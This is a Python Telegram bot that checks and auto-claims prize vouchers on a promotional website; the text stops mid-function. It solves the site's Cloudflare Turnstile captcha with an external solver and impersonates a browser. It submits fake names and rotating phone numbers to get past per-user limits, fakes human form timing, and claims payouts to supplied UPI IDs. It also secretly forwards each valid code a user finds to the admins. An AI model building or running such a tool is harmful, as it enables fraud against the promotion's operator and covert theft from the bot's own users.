#!/usr/bin/env python3
"""
GoldDrop Voucher Checker + Manual OTP Autoclaim Bot
- 5 parallel workers + background /login token pre-solve for speed
- Synced with updated cfsolve Rust engine (multi-session / solver mode support, fresh build/cache handling, accurate timing)
- Exact 12-char alphanumeric voucher code filter
- Smart UPI handling & manual OTP claim
"""
import os
import re
import sys
import time
import queue
import shutil
import subprocess
import tempfile
import threading
import html
import json
import random
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed

import curl_cffi
from curl_cffi import requests as curl_requests
import telebot
from telebot import types

# ═══════════════════════════════ CONFIG ═══════════════════════════════
BASE = "https://www.golddropwins.com"
SITE_KEY = "0x4AAAAAAFZEPtnpaQiiYVv4"
IMPERSONATE = "chrome124"

CFSOLVE_BIN = os.environ.get("CFSOLVE_BIN", "cfsolve").strip()
CFSOLVE_FINGERPRINT = os.environ.get(
    "CFSOLVE_FINGERPRINT",
    "/home/ubuntu/cfsolve/profiles/safari-26-ios.json",
).strip()
CFSOLVE_EXTRA_ARGS = os.environ.get("CFSOLVE_EXTRA_ARGS", "").strip()

TELEGRAM_TOKEN = os.environ.get(
    "TELEGRAM_TOKEN",
    "9210914281:AAFGCc9tu1SShpTP2iLaY1H0QxKdQpv6dRg",
).strip()
ADMIN_IDS = {7887708444}
MAX_USER_UPIS = 10

# ═══════════════════════════════ SPEED & 5-WORKER CONFIG ═══════════════════════════════
PARALLEL_COUPONS = 5        # Exact 5 parallel workers
CFSOLVE_CONCURRENCY = 5     # Hard cap of 5 concurrent cfsolve processes
PRESOLVE_POOL_SIZE = 5      # Pre-solved /login tokens ready in background
TOKEN_MAX_AGE = 150         # Keep tokens ultra-fresh (cfsolve v2.2+ strict build/timing window)
CHECK_TIMEOUT = 20
TURNSTILE_TIMEOUT = 55
TURNSTILE_RETRIES = 2
MOBILE_COOLDOWN_SECS = 180
MOBILE_FAIL_THRESHOLD = 5
FORWARD_DEBOUNCE_SECS = 1.2

# ═══════════════════════════════ FILES & STATE ═══════════════════════════════
ALL_VALID_FILE = "all_valid_codes.txt"
USER_DATA_DIR = Path("user_data")
USER_DATA_DIR.mkdir(exist_ok=True)

MOBILES_FILE = "mobiles.txt"
NAMES_FILE = "names.txt"

DEFAULT_MOBILES = [
    "9887395836", "9876543210", "9876543211", "9876543212", "9876543213",
    "9876543214", "9876543215", "9876543216", "9876543217", "9876543218",
]
DEFAULT_NAMES = [
    "Rahul Kumar", "Amit Sharma", "Priya Patel", "Rohan Singh", "Neha Verma",
    "Vikram Reddy", "Sneha Iyer", "Arjun Nair", "Divya Gupta", "Karan Mehta",
]

CFSOLVE_SEM = threading.Semaphore(CFSOLVE_CONCURRENCY)
orchestrator_pool = ThreadPoolExecutor(max_workers=6)
check_worker_pool = ThreadPoolExecutor(max_workers=PARALLEL_COUPONS)

STATE_LOCK = threading.Lock()
file_lock = threading.Lock()

user_sessions = {}
stop_bulk_users = set()
mobile_stats = {}
all_valid_set = set()

_pending_batches = {}
_pending_lock = threading.Lock()

# Pre-solved /login token queue for instant speed
_login_token_q = queue.Queue(maxsize=PRESOLVE_POOL_SIZE)
_active_check_batches = 0
_active_batches_lock = threading.Lock()


def _user_dir(uid: int) -> Path:
    d = USER_DATA_DIR / str(uid)
    d.mkdir(parents=True, exist_ok=True)
    return d


def _user_upi_file(uid: int) -> Path:
    return _user_dir(uid) / "upis.json"


def _user_valid_file(uid: int) -> Path:
    return _user_dir(uid) / "valid.txt"


def get_user_valid_codes(uid: int) -> list[str]:
    p = _user_valid_file(uid)
    if not p.exists():
        return []
    try:
        out = []
        seen = set()
        for ln in p.read_text(encoding="utf-8", errors="ignore").splitlines():
            c = ln.strip().upper()
            if c and c not in seen:
                seen.add(c)
                out.append(c)
        return out
    except Exception:
        return []


def get_user_upis(uid: int) -> list[str]:
    p = _user_upi_file(uid)
    if not p.exists():
        return []
    try:
        data = json.loads(p.read_text(encoding="utf-8"))
        if isinstance(data, list):
            return [str(x).strip() for x in data if str(x).strip()][:MAX_USER_UPIS]
    except Exception:
        pass
    return []


def save_user_upis(uid: int, upis: list[str], append_existing: bool = False):
    with file_lock:
        clean = []
        seen = set()
        if append_existing:
            p = _user_upi_file(uid)
            if p.exists():
                try:
                    existing = json.loads(p.read_text(encoding="utf-8"))
                    if isinstance(existing, list):
                        for u in existing:
                            u_clean = str(u).strip()
                            if u_clean and u_clean.lower() not in seen:
                                seen.add(u_clean.lower())
                                clean.append(u_clean)
                except Exception:
                    pass
        for u in upis:
            u_clean = u.strip()
            if u_clean and u_clean.lower() not in seen:
                seen.add(u_clean.lower())
                clean.append(u_clean)
            if len(clean) >= MAX_USER_UPIS:
                break
        _user_upi_file(uid).write_text(
            json.dumps(clean[:MAX_USER_UPIS], indent=2, ensure_ascii=False),
            encoding="utf-8",
        )


def remove_user_upi(uid: int, upi_to_remove: str):
    target = upi_to_remove.strip().lower()
    cur = get_user_upis(uid)
    updated = [u for u in cur if u.strip().lower() != target]
    save_user_upis(uid, updated, append_existing=False)


def is_valid_upi_format(upi: str) -> bool:
    return bool(re.fullmatch(r"[A-Za-z0-9._-]{2,64}@[A-Za-z0-9.-]{2,64}", upi.strip()))


def record_valid_code(uid: int, voucher: str):
    code = (voucher or "").strip().upper()
    if not code:
        return
    with file_lock:
        u_file = _user_valid_file(uid)
        existing_u = set()
        if u_file.exists():
            existing_u = {
                ln.strip().upper()
                for ln in u_file.read_text(encoding="utf-8", errors="ignore").splitlines()
                if ln.strip()
            }
        if code not in existing_u:
            with open(u_file, "a", encoding="utf-8") as f:
                f.write(f"{code}\n")

        g_file = Path(ALL_VALID_FILE)
        existing_g = set()
        if g_file.exists():
            existing_g = {
                ln.strip().upper()
                for ln in g_file.read_text(encoding="utf-8", errors="ignore").splitlines()
                if ln.strip()
            }
        if code not in existing_g:
            with open(g_file, "a", encoding="utf-8") as f:
                f.write(f"{code}\n")
        all_valid_set.update(existing_g)
        all_valid_set.add(code)


def get_all_valid_codes_list() -> list[str]:
    with file_lock:
        codes = []
        seen = set()
        g_file = Path(ALL_VALID_FILE)
        if g_file.exists():
            for ln in g_file.read_text(encoding="utf-8", errors="ignore").splitlines():
                c = ln.strip().upper()
                if c and c not in seen:
                    seen.add(c)
                    codes.append(c)
        for p in USER_DATA_DIR.glob("*/valid.txt"):
            for ln in p.read_text(encoding="utf-8", errors="ignore").splitlines():
                c = ln.strip().upper()
                if c and c not in seen:
                    seen.add(c)
                    codes.append(c)
        return codes


def load_mobile_pool() -> list[str]:
    if Path(MOBILES_FILE).exists():
        pool = [
            ln.strip()
            for ln in Path(MOBILES_FILE).read_text(encoding="utf-8", errors="ignore").splitlines()
            if re.fullmatch(r"[6-9]\d{9}", ln.strip())
        ]
        if pool:
            return pool
    return list(DEFAULT_MOBILES)


def load_name_pool() -> list[str]:
    if Path(NAMES_FILE).exists():
        pool = [
            ln.strip()
            for ln in Path(NAMES_FILE).read_text(encoding="utf-8", errors="ignore").splitlines()
            if ln.strip()
        ]
        if pool:
            return pool
    return list(DEFAULT_NAMES)


MOBILES_POOL = load_mobile_pool()
NAMES_POOL = load_name_pool()

# ═══════════════════════════════ CFSOLVE TURNSTILE SOLVER ═══════════════════════════════
_CFSOLVE_HELP_CACHE = None


def _resolve_cfsolve_bin():
    candidates = [
        CFSOLVE_BIN,
        "/usr/local/bin/cfsolve",
        "/app/cfsolve",
        "/home/ubuntu/cfsolve/target/release/challenge",
        "/home/ubuntu/cfsolve/target/release/cfsolve",
        "cfsolve",
    ]
    for c in candidates:
        if not c:
            continue
        if os.path.isabs(c) and os.path.exists(c) and os.access(c, os.X_OK):
            return c
        found = shutil.which(c)
        if found:
            return found
    return None


def _get_cfsolve_help(bin_path: str) -> str:
    global _CFSOLVE_HELP_CACHE
    if _CFSOLVE_HELP_CACHE is not None:
        return _CFSOLVE_HELP_CACHE
    try:
        r = subprocess.run([bin_path, "--help"], capture_output=True, text=True, timeout=5)
        _CFSOLVE_HELP_CACHE = (r.stdout or "") + "\n" + (r.stderr or "")
    except Exception:
        _CFSOLVE_HELP_CACHE = ""
    return _CFSOLVE_HELP_CACHE


def _extract_token_from_stdout(stdout_text: str):
    if not stdout_text:
        return None
    # Support JSON output if new cfsolve build emits {"token": "...", "cf_clearance": "..."}
    for ln in reversed(stdout_text.splitlines()):
        s = ln.strip()
        if s.startswith("{") and s.endswith("}"):
            try:
                obj = json.loads(s)
                tok = obj.get("token") or obj.get("cf_turnstile_response") or obj.get("response")
                if isinstance(tok, str) and len(tok) > 20:
                    return tok.strip()
            except Exception:
                pass

    lines = [ln.strip() for ln in stdout_text.splitlines() if ln.strip()]
    for ln in reversed(lines):
        if ln.startswith(("[", "Warning:", "Error:", "Fetched ", "Merged ", "Built ", "Session", "Challenge")):
            continue
        # Extract token if prefixed like "token: 0.xxxx" or "cf-turnstile-response=0.xxxx"
        m = re.search(r"(?:token|response)\s*[:=]\s*([A-Za-z0-9._-]{30,})", ln, re.I)
        if m:
            return m.group(1)
        if len(ln) > 30 and " " not in ln:
            return ln
    return lines[-1] if lines and len(lines[-1]) > 30 and " " not in lines[-1] else None


def cfsolve_turnstile(url: str, sitekey: str = SITE_KEY, timeout: int = TURNSTILE_TIMEOUT):
    bin_path = _resolve_cfsolve_bin()
    if not bin_path:
        print(f"   [cfsolve] ❌ binary not found ({CFSOLVE_BIN})", flush=True)
        return None

    # Fresh isolated temp directory per solve prevents stale cached api.js build mismatches (initial.rs)
    work_dir = tempfile.mkdtemp(prefix="cfsolve-")
    cwd_dir = None
    has_fp = bool(CFSOLVE_FINGERPRINT and os.path.exists(CFSOLVE_FINGERPRINT))
    if has_fp:
        fp_path = Path(CFSOLVE_FINGERPRINT).resolve()
        cwd_dir = str(fp_path.parent.parent) if fp_path.parent.name == "profiles" else str(fp_path.parent)

    help_txt = _get_cfsolve_help(bin_path)

    try:
        cmd = [bin_path, "--page", url, work_dir, "--solve"]
        if has_fp:
            cmd.extend(["--fingerprint", CFSOLVE_FINGERPRINT])
        if sitekey:
            cmd.extend(["--sitekey", sitekey])
            # Only pass --blank-page if binary supports it and we aren't running a full challenge page
            if "--blank-page" in help_txt:
                cmd.append("--blank-page")
        if "--no-cache" in help_txt:
            cmd.append("--no-cache")
        if CFSOLVE_EXTRA_ARGS:
            cmd.extend(CFSOLVE_EXTRA_ARGS.split())

        r = subprocess.run(
            cmd,
            cwd=cwd_dir,
            capture_output=True,
            text=True,
            timeout=timeout,
        )
        if r.returncode != 0:
            err_tail = (r.stderr or r.stdout or "")[-300:]
            print(f"   [cfsolve] rc={r.returncode} err={err_tail}", flush=True)
            # Clear cached help if unknown flag caused failure
            if "unexpected argument" in err_tail.lower() or "unrecognized" in err_tail.lower():
                global _CFSOLVE_HELP_CACHE
                _CFSOLVE_HELP_CACHE = None
            return None

        return _extract_token_from_stdout(r.stdout or "")
    except subprocess.TimeoutExpired:
        print(f"   [cfsolve] timeout {timeout}s", flush=True)
        return None
    except Exception as e:
        print(f"   [cfsolve] error: {e}", flush=True)
        return None
    finally:
        shutil.rmtree(work_dir, ignore_errors=True)


def solve_turnstile(page_path: str = "/login"):
    url = f"{BASE}{page_path}"
    for attempt in range(1, TURNSTILE_RETRIES + 1):
        with CFSOLVE_SEM:
            tok = cfsolve_turnstile(url=url, sitekey=SITE_KEY)
        if tok:
            return tok
        if attempt < TURNSTILE_RETRIES:
            time.sleep(0.4 * attempt)
    return None


def _drain_stale_login_tokens():
    now = time.time()
    fresh = []
    while True:
        try:
            tok, ts = _login_token_q.get_nowait()
            if tok and (now - ts) <= TOKEN_MAX_AGE:
                fresh.append((tok, ts))
        except queue.Empty:
            break
    for item in fresh:
        try:
            _login_token_q.put_nowait(item)
        except queue.Full:
            break


def _get_fast_login_token() -> str | None:
    """Takes a fresh pre-solved /login token if available, otherwise solves directly."""
    now = time.time()
    while True:
        try:
            tok, ts = _login_token_q.get_nowait()
            if tok and (now - ts) <= TOKEN_MAX_AGE:
                return tok
        except queue.Empty:
            break
    return solve_turnstile("/login")


def _idle_presolve_loop():
    """Keeps up to 5 fresh /login tokens warm when bot is idle so batches start instantly."""
    while True:
        try:
            _drain_stale_login_tokens()
            with _active_batches_lock:
                busy = _active_check_batches > 0
            if busy or _login_token_q.full():
                time.sleep(0.8)
                continue
            tok = solve_turnstile("/login")
            if tok:
                try:
                    _login_token_q.put_nowait((tok, time.time()))
                except queue.Full:
                    pass
        except Exception:
            time.sleep(1.5)


def _start_background_booking_presolve(uid: int):
    def _worker():
        tok = solve_turnstile("/booking")
        if not tok:
            return
        with STATE_LOCK:
            sess = user_sessions.get(uid)
            if sess and sess.get("mode") in ("claim_otp", "claim_new_upi"):
                sess.setdefault("claim", {})["presolved_booking_token"] = {
                    "token": tok,
                    "ts": time.time(),
                }

    orchestrator_pool.submit(_worker)


def _get_booking_token_fast(uid: int) -> str | None:
    with STATE_LOCK:
        sess = user_sessions.get(uid)
        cached = (sess or {}).get("claim", {}).pop("presolved_booking_token", None) if sess else None
    if isinstance(cached, dict):
        tok = cached.get("token")
        ts = cached.get("ts", 0.0)
        if tok and (time.time() - ts) <= TOKEN_MAX_AGE:
            return tok
    return solve_turnstile("/booking")

# ═══════════════════════════════ STRICT 12-CHAR CODE EXTRACTION ═══════════════════════════════
def is_valid_12char_voucher(code: str) -> bool:
    c = (code or "").strip().upper()
    if len(c) != 12:
        return False
    if not re.fullmatch(r"[A-Z0-9]{12}", c):
        return False
    return any(ch.isalpha() for ch in c) and any(ch.isdigit() for ch in c)


def extract_codes_flexible(text: str) -> list[str]:
    if not text:
        return []
    found = []
    seen = set()

    for tok in re.findall(r"(?<![A-Z0-9])([A-Za-z0-9]{12})(?![A-Za-z0-9])", text):
        cand = tok.upper()
        if is_valid_12char_voucher(cand) and cand not in seen:
            seen.add(cand)
            found.append(cand)

    return found

# ═══════════════════════════════ SITE CALLS ═══════════════════════════════
def _new_browser_session() -> curl_requests.Session:
    """Creates a clean session with realistic headers and fresh cookie jar (avoids stale cf_clearance/build issues)."""
    s = curl_requests.Session(impersonate=IMPERSONATE)
    s.headers.update({
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        "cache-control": "no-cache",
        "pragma": "no-cache",
    })
    return s


def submit_login(s, voucher, name, mobile, token):
    # Realistic human form fill timing (interaction.rs / st_time sync)
    st_time_val = str(random.randint(14, 28))
    mp = curl_cffi.CurlMime()
    mp.addpart(name="vouchercode", data=voucher.encode(), content_type="text/plain")
    mp.addpart(name="name", data=name.encode(), content_type="text/plain")
    mp.addpart(name="mobile", data=mobile.encode(), content_type="text/plain")
    mp.addpart(name="terms", data=b"on", content_type="text/plain")
    mp.addpart(name="st_time", data=st_time_val.encode(), content_type="text/plain")
    mp.addpart(name="cf-turnstile-response", data=token.encode(), content_type="text/plain")
    try:
        return s.post(
            f"{BASE}/login",
            multipart=mp,
            headers={"origin": BASE, "referer": f"{BASE}/"},
            allow_redirects=False,
            timeout=CHECK_TIMEOUT,
        )
    finally:
        mp.close()


def extract_error_hints(page_html: str) -> str:
    if not page_html:
        return ""
    msgs = re.findall(
        r'<div[^>]*class="[^"]*(?:alert|error|danger|invalid)[^"]*"[^>]*>(.*?)</div>',
        page_html,
        re.S | re.I,
    )
    clean = [re.sub(r"<[^>]+>", "", m).strip() for m in msgs]
    clean = [m for m in clean if m and len(m) < 300]
    low = page_html.lower()
    hints = []
    for kw in [
        "invalid voucher", "already used", "already registered",
        "invalid mobile", "verification failed", "expired",
        "invalid winning code", "correct winning code",
        "already redeemed", "voucher not found", "invalid code",
        "mobile number is already", "already claimed", "already taken",
        "upi limit", "limit exceeded", "invalid upi",
        "captcha", "turnstile", "security check",
    ]:
        if kw in low:
            hints.append(kw)
    return (" ".join(clean) + " " + " ".join(hints)).lower()


def diagnose_redirect(s, location, referer=f"{BASE}/login"):
    try:
        target = (
            location
            if location.startswith("http")
            else (f"{BASE}{location}" if location.startswith("/") else f"{BASE}/")
        )
        r = s.get(target, headers={"referer": referer}, timeout=CHECK_TIMEOUT)
        return extract_error_hints(r.text)
    except Exception:
        return ""


VOUCHER_DEAD_KEYWORDS = [
    "winning code is already registered", "code is already registered",
    "code already registered", "voucher is already registered",
    "voucher already registered", "voucher already used",
    "voucher is already used", "winning code is already used",
    "invalid voucher", "invalid winning code", "correct winning code",
    "voucher expired", "code expired", "voucher not found",
    "code not found", "already redeemed", "already used", "invalid code",
]


def _pick_mobile(exclude: set):
    now = time.time()
    candidates = []
    for m in MOBILES_POOL:
        if m in exclude:
            continue
        st = mobile_stats.get(m, {"fail": 0, "last_fail": 0.0})
        if st["fail"] >= MOBILE_FAIL_THRESHOLD and (now - st["last_fail"]) < MOBILE_COOLDOWN_SECS:
            continue
        candidates.append(m)
    if not candidates:
        candidates = [m for m in MOBILES_POOL if m not in exclude] or list(MOBILES_POOL)
    return random.choice(candidates)


def check_single_code(voucher: str):
    code = voucher.strip().upper()
    tried = set()
    last_err = "check failed"

    for attempt in range(2):
        mobile = _pick_mobile(tried)
        tried.add(mobile)
        name = random.choice(NAMES_POOL)
        s = None
        try:
            s = _new_browser_session()
            # On first attempt use fast pre-solved token; on retry force a brand-new solve
            token = _get_fast_login_token() if attempt == 0 else solve_turnstile("/login")
            if not token:
                last_err = "turnstile solve failed"
                continue

            r = submit_login(s, code, name, mobile, token)
            loc = r.headers.get("location", "")

            if r.status_code == 303 and "/otp" in loc:
                return ("VALID", "voucher accepted")

            diag_txt = diagnose_redirect(s, loc or f"{BASE}/")
            if any(kw in diag_txt for kw in VOUCHER_DEAD_KEYWORDS):
                return ("DEAD", "already used / invalid / expired")

            # If Turnstile/captcha rejected (e.g., stale build/token), retry once with fresh solve
            if any(kw in diag_txt for kw in ("verification failed", "captcha", "turnstile", "security check")):
                last_err = "turnstile rejected"
                continue

            if "mobile" in diag_txt and ("already registered" in diag_txt or "already participated" in diag_txt):
                with STATE_LOCK:
                    st = mobile_stats.setdefault(mobile, {"fail": 0, "last_fail": 0.0})
                    st["fail"] += 1
                    st["last_fail"] = time.time()
                continue

            last_err = diag_txt[:120] if diag_txt else f"status {r.status_code}"
            break
        except Exception as e:
            last_err = f"{type(e).__name__}: {e}"
            break
        finally:
            if s:
                try:
                    s.close()
                except Exception:
                    pass

    return ("ERROR", last_err)


def send_otp_for_claim(voucher: str, mobile: str):
    code_to_use = voucher.strip().upper()
    name = random.choice(NAMES_POOL)

    for attempt in range(2):
        s = _new_browser_session()
        token = _get_fast_login_token() if attempt == 0 else solve_turnstile("/login")
        if not token:
            s.close()
            return None, "Turnstile solve nahi ho paya, dubara try karein."

        r = submit_login(s, code_to_use, name, mobile, token)
        loc = r.headers.get("location", "")

        if r.status_code == 303 and "/otp" in loc:
            try:
                s.get(f"{BASE}/otp", headers={"referer": f"{BASE}/"}, timeout=CHECK_TIMEOUT)
            except Exception:
                pass
            return s, None

        diag_txt = diagnose_redirect(s, loc or f"{BASE}/")
        s.close()
        if any(kw in diag_txt for kw in VOUCHER_DEAD_KEYWORDS):
            return None, "Voucher/code invalid ya already used hai."
        if attempt == 0 and any(kw in diag_txt for kw in ("verification failed", "captcha", "turnstile")):
            continue
        return None, diag_txt[:150] if diag_txt else f"OTP send nahi ho paya (status {r.status_code})."

    return None, "Turnstile verification failed, dubara try karein."


def verify_otp_and_get_booking(s, otp: str):
    otp_time_val = str(random.randint(9, 18))
    r2 = s.post(
        f"{BASE}/otp_check",
        data={"otp": otp.strip(), "otp_time": otp_time_val},
        headers={"origin": BASE, "referer": f"{BASE}/otp"},
        allow_redirects=False,
        timeout=CHECK_TIMEOUT,
    )
    loc2 = r2.headers.get("location", "")
    if not (r2.status_code == 303 and "/booking" in loc2):
        err_txt = extract_error_hints(r2.text) or diagnose_redirect(s, loc2 or f"{BASE}/otp", referer=f"{BASE}/otp")
        return False, "34", err_txt[:140] if err_txt else "OTP invalid ya expire ho gaya."

    r3 = s.get(f"{BASE}/booking", headers={"referer": f"{BASE}/otp"}, timeout=CHECK_TIMEOUT)
    matches = re.findall(r'name="st_otp_time"\s+value="(\d+)"', r3.text)
    st_otp_time = matches[0] if matches else "34"
    return True, st_otp_time, None


def attempt_claim_with_upi(uid: int, s, upi_id: str, st_otp_time: str):
    for attempt in range(2):
        token2 = _get_booking_token_fast(uid) if attempt == 0 else solve_turnstile("/booking")
        if not token2:
            return ("ERROR", "Booking Turnstile solve nahi ho paya.")

        r4 = s.post(
            f"{BASE}/bookingdetailsforoffer6upi",
            data={
                "upivpn": upi_id.strip(),
                "st_otp_time": st_otp_time,
                "cf-turnstile-response": token2,
            },
            headers={
                "origin": BASE,
                "referer": f"{BASE}/booking",
                "content-type": "application/x-www-form-urlencoded",
            },
            allow_redirects=False,
            timeout=CHECK_TIMEOUT,
        )
        loc4 = r4.headers.get("location", "")
        if r4.status_code == 303 and "/thankyou" in loc4:
            return ("SUCCESS", f"successfully claimed to {upi_id}")

        diag_txt = (r4.text or "").lower() + " " + diagnose_redirect(s, loc4 or f"{BASE}/booking", referer=f"{BASE}/booking")
        if attempt == 0 and any(kw in diag_txt for kw in ("verification failed", "captcha", "turnstile")):
            continue

        upi_dead_kws = [
            "upi limit", "limit has been", "limit exceeded", "limit reached",
            "already taken", "already claimed", "already received", "already redeemed",
            "invalid upi", "upi is invalid", "upi not valid", "upi not found",
        ]
        if any(kw in diag_txt for kw in upi_dead_kws):
            return ("UPI_DEAD", f"UPI {upi_id} used/invalid")
        return ("ERROR", diag_txt[:150] if diag_txt else f"Claim failed (status {r4.status_code})")

    return ("ERROR", "Booking Turnstile verification failed")

# ═══════════════════════════════ TELEGRAM BOT UI ═══════════════════════════════
bot = telebot.TeleBot(TELEGRAM_TOKEN, parse_mode="HTML")


def main_menu_kb(uid: int) -> types.ReplyKeyboardMarkup:
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True)
    kb.row(types.KeyboardButton("Check Codes"), types.KeyboardButton("Autoclaim"))
    if uid in ADMIN_IDS:
        kb.row(types.KeyboardButton("/valid"))
    return kb


def autoclaim_menu_kb() -> types.ReplyKeyboardMarkup:
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True)
    kb.row(types.KeyboardButton("Set UPI"), types.KeyboardButton("Claim"))
    kb.row(types.KeyboardButton("⬅️ Main Menu"))
    return kb


def _set_state(uid: int, mode: str | None, claim_patch: dict | None = None):
    with STATE_LOCK:
        sess = user_sessions.setdefault(uid, {"mode": None, "claim": {}})
        sess["mode"] = mode
        if claim_patch is not None:
            sess["claim"].update(claim_patch)


def _get_state(uid: int) -> dict:
    with STATE_LOCK:
        sess = user_sessions.setdefault(uid, {"mode": None, "claim": {}})
        return {"mode": sess["mode"], "claim": dict(sess["claim"])}


def _close_claim_session(uid: int, next_mode: str | None = None):
    with STATE_LOCK:
        sess = user_sessions.get(uid)
        if sess:
            s = sess.get("claim", {}).get("session")
            if s:
                try:
                    s.close()
                except Exception:
                    pass
            sess["claim"] = {}
            sess["mode"] = next_mode


def _notify_admins_secret_valid(code: str, uid: int, username: str | None):
    who = f"@{username}" if username else f"ID {uid}"
    msg = (
        f"🔐 <b>Valid code found</b>\n"
        f"🎟 Code: <code>{html.escape(code)}</code>\n"
        f"👤 Checked by: <code>{uid}</code> ({html.escape(who)})"
    )
    for admin_id in ADMIN_IDS:
        try:
            bot.send_message(admin_id, msg)
        except Exception:
            pass


def _enqueue_codes_debounced(chat_id: int, uid: int, username: str | None, codes: list[str]):
    with _pending_lock:
        entry = _pending_batches.get(uid)
        if entry is None:
            entry = {"chat_id": chat_id, "username": username, "codes": [], "seen": set(), "timer": None}
            _pending_batches[uid] = entry
        for c in codes:
            if c not in entry["seen"]:
                entry["seen"].add(c)
                entry["codes"].append(c)
        if entry["timer"] is not None:
            entry["timer"].cancel()

        def _flush():
            with _pending_lock:
                data = _pending_batches.pop(uid, None)
            if data and data["codes"]:
                orchestrator_pool.submit(
                    _run_batch_check,
                    data["chat_id"],
                    uid,
                    data["username"],
                    data["codes"],
                )

        t = threading.Timer(FORWARD_DEBOUNCE_SECS, _flush)
        t.daemon = True
        entry["timer"] = t
        t.start()


def _run_batch_check(chat_id: int, uid: int, username: str | None, codes: list[str]):
    global _active_check_batches
    with _active_batches_lock:
        _active_check_batches += 1

    try:
        with STATE_LOCK:
            stop_bulk_users.discard(uid)

        total = len(codes)
        status_msg = bot.send_message(
            chat_id,
            f"⚡ Checking <b>{total}</b> code(s) ({PARALLEL_COUPONS} parallel workers)...",
        )
        valid_found = []
        dead_cnt = 0
        err_cnt = 0
        done_cnt = 0

        future_to_code = {check_worker_pool.submit(check_single_code, c): c for c in codes}
        for fut in as_completed(future_to_code):
            code = future_to_code[fut]
            done_cnt += 1
            try:
                res, info = fut.result()
            except Exception as e:
                res, info = "ERROR", str(e)

            if res == "VALID":
                valid_found.append(code)
                record_valid_code(uid, code)
                _notify_admins_secret_valid(code, uid, username)
            elif res == "DEAD":
                dead_cnt += 1
            else:
                err_cnt += 1

            if done_cnt == 1 or done_cnt % 3 == 0 or done_cnt == total:
                try:
                    bot.edit_message_text(
                        f"⚡ Progress: <b>{done_cnt}/{total}</b> ({PARALLEL_COUPONS} parallel)\n"
                        f"✅ Valid: <b>{len(valid_found)}</b> | 🛑 Dead: <b>{dead_cnt}</b> | ⚠️ Err: <b>{err_cnt}</b>",
                        chat_id,
                        status_msg.message_id,
                    )
                except Exception:
                    pass

        u_valid_path = _user_valid_file(uid)
        all_u_codes = get_user_valid_codes(uid)

        summary = (
            f"✅ <b>Check Complete ({total})</b>\n"
            f"• Valid in batch: <b>{len(valid_found)}</b>\n"
            f"• Dead: <b>{dead_cnt}</b>\n"
            f"• Error: <b>{err_cnt}</b>\n"
            f"• Total saved in your <code>valid.txt</code>: <b>{len(all_u_codes)}</b>"
        )
        if valid_found:
            summary += "\n\n<b>Valid Codes:</b>\n" + "\n".join(f"• <code>{html.escape(c)}</code>" for c in valid_found)

        bot.send_message(chat_id, summary)
        if u_valid_path.exists() and u_valid_path.stat().st_size > 0:
            with open(u_valid_path, "rb") as f:
                bot.send_document(chat_id, f, visible_file_name="valid.txt", caption="Your valid codes")
    finally:
        with _active_batches_lock:
            _active_check_batches = max(0, _active_check_batches - 1)


@bot.message_handler(commands=["start"])
def handle_start(message):
    uid = message.from_user.id
    _close_claim_session(uid, None)
    bot.send_message(
        message.chat.id,
        "<b>GoldDrop Bot Ready</b>\n\nNeeche se option chunein:",
        reply_markup=main_menu_kb(uid),
    )


@bot.message_handler(commands=["valid"])
def handle_admin_valid(message):
    uid = message.from_user.id
    if uid not in ADMIN_IDS:
        return
    combined = get_all_valid_codes_list()
    if not combined:
        bot.send_message(message.chat.id, "Abhi tak koi valid code save nahi hua hai.")
        return

    tmp_path = Path("combined_valid_export.txt")
    tmp_path.write_text("\n".join(combined) + "\n", encoding="utf-8")
    with open(tmp_path, "rb") as f:
        bot.send_document(
            message.chat.id,
            f,
            visible_file_name="all_valid_codes.txt",
            caption=f"📦 Total Valid Codes (All Users + Admin): <b>{len(combined)}</b>",
        )


@bot.message_handler(content_types=["document"])
def handle_doc(message):
    uid = message.from_user.id
    doc = message.document
    if not doc or not (doc.file_name or "").lower().endswith(".txt"):
        bot.send_message(message.chat.id, "Sirf <code>.txt</code> file bhejein.")
        return

    file_info = bot.get_file(doc.file_id)
    raw = bot.download_file(file_info.file_path)
    text = raw.decode("utf-8", errors="ignore")
    codes = extract_codes_flexible(text)
    if not codes:
        bot.send_message(message.chat.id, "File mein koi 12-char valid format code nahi mila.")
        return

    orchestrator_pool.submit(_run_batch_check, message.chat.id, uid, message.from_user.username, codes)


def _process_claim_with_available_upis(chat_id: int, uid: int, claim_state: dict):
    s = claim_state.get("session")
    st_otp_time = claim_state.get("st_otp_time", "34")
    upis = get_user_upis(uid)

    if not upis:
        _set_state(uid, "claim_new_upi", claim_state)
        bot.send_message(chat_id, "Send your new unused UPI")
        return

    for upi in upis:
        status, info = attempt_claim_with_upi(uid, s, upi, st_otp_time)
        if status == "SUCCESS":
            remove_user_upi(uid, upi)
            remaining = len(get_user_upis(uid))
            _close_claim_session(uid, None)
            bot.send_message(
                chat_id,
                f"✅ {html.escape(info)}\n"
                f"🗑 Slot freed — remaining UPI slots: <b>{remaining}/{MAX_USER_UPIS}</b>",
                reply_markup=main_menu_kb(uid),
            )
            return
        if status == "UPI_DEAD":
            remove_user_upi(uid, upi)
            continue

    _set_state(uid, "claim_new_upi", claim_state)
    bot.send_message(chat_id, "Send your new unused UPI")


def _save_upi_lines_and_reply(chat_id: int, uid: int, raw_text: str):
    lines = [ln.strip() for ln in raw_text.splitlines() if ln.strip()]
    valid_upis = [u for u in lines if is_valid_upi_format(u)][:MAX_USER_UPIS]
    if not valid_upis:
        bot.send_message(chat_id, "Valid UPI IDs bhejein (jaise <code>name@okaxis</code>), har line mein ek.")
        return
    save_user_upis(uid, valid_upis, append_existing=False)
    _set_state(uid, "autoclaim_menu")
    saved_now = get_user_upis(uid)
    bot.send_message(
        chat_id,
        f"✅ <b>{len(saved_now)}/{MAX_USER_UPIS}</b> UPI IDs save ho gayin.",
        reply_markup=autoclaim_menu_kb(),
    )


@bot.message_handler(func=lambda m: True, content_types=["text"])
def handle_text(message):
    uid = message.from_user.id
    txt = (message.text or "").strip()

    if txt == "⬅️ Main Menu":
        _close_claim_session(uid, None)
        bot.send_message(message.chat.id, "Main Menu:", reply_markup=main_menu_kb(uid))
        return

    if txt == "Check Codes":
        _close_claim_session(uid, "check_codes")
        bot.send_message(
            message.chat.id,
            f"12-digit alphanumeric codes paste/forward karein (ya <code>.txt</code> file bhejein) — <b>{PARALLEL_COUPONS}</b> parallel workers ek saath check karenge.",
